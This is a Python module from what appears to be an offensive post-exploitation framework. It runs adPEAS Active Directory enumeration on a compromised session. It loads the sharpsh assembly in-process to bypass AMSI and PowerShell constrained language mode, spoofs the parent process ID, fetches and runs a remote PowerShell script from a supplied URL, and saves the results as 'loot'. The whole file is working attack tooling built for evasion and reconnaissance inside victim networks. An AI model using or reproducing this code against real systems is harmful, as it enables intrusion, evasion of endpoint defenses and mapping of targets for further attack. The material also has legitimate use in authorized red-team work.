"""
ADPeas Operation: Active Directory enumeration via ADPeas.ps1.

Two execution paths:
- run_adpeas: via sharpsh (AMSI/CLM bypass, in-memory)
- run_adpeas_cradle: via PowerShell cradle (in execution.py)
"""

import base64

from .base import (
    BaseOperation, save_loot_file,
    execute_assembly_inprocess, parse_process_params, resolve_ppid,
)


async def run_adpeas(op_id: str, session_id: str, params: dict):
    """Execute adPEAS via sharpsh for AD enumeration (AMSI/CLM bypass).

    Parameters (from action template):
        script_url: URL hosting adPEAS.ps1
    """
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    script_url = params.get("script_url", "").strip()
    if not script_url:
        op.log("No adPEAS.ps1 URL provided", level="error")
        return

    # Locate the sharpsh alias assembly
    from .bof import get_alias_path

    alias_path = get_alias_path("sharpsh")
    if alias_path is None:
        op.log(
            "sharpsh not found -- install via: armory install sharpsh",
            level="error",
        )
        return

    assembly_data = alias_path.read_bytes()
    op.log(f"Loaded sharpsh: {alias_path.name} ({len(assembly_data)} bytes)")

    # Resolve process spoofing config
    proc_cfg = parse_process_params(params)
    ppid = await resolve_ppid(session, proc_cfg["ppid"])
    op.log(f"Process config: {proc_cfg['process']} (PPID: {proc_cfg['ppid']} -> {ppid or 'none'})")

    # Encode the PS command as base64 for sharpsh -e flag
    invoke_cmd = "Invoke-adPEAS"
    encoded_cmd = base64.b64encode(invoke_cmd.encode("utf-8")).decode("ascii")

    # sharpsh args: -u <url> -e -c <base64_command>
    arg_list = ["-u", script_url, "-e", "-c", encoded_cmd]
    op.log(f"[*] execute-assembly --in-process -- sharpsh -u {script_url} -e -c <{invoke_cmd}>")

    try:
        result = await execute_assembly_inprocess(
            session,
            assembly=assembly_data,
            arguments=arg_list,
            timeout=600,
            process=proc_cfg["process"],
            ppid=ppid,
            process_args=proc_cfg["process_args"],
        )

        if result.Response and result.Response.Err:
            op.log(f"adPEAS error: {result.Response.Err}", level="error")
            return

        output = result.Output.decode("utf-8", errors="replace") if result.Output else ""
        if output.strip():
            local = save_loot_file(op.op_id, op.session_id, "adpeas_sharpsh_output.txt", output.encode())
            op.store_loot(
                "enumeration",
                "adPEAS Results (sharpsh)",
                file_path=local,
                description="adPEAS AD enumeration via sharpsh",
                size_bytes=len(output),
            )
            op.log(f"adPEAS output collected ({len(output)} bytes)")
            display = output[:102400]
            if len(output) > 102400:
                display += f"\n\n[... truncated, {len(output):,} bytes total — see Results for full output]"
            op.log(display, level="output")
        else:
            op.log("adPEAS executed (no output)")
    except Exception as e:
        op.log(f"adPEAS failed: {e}", level="error")
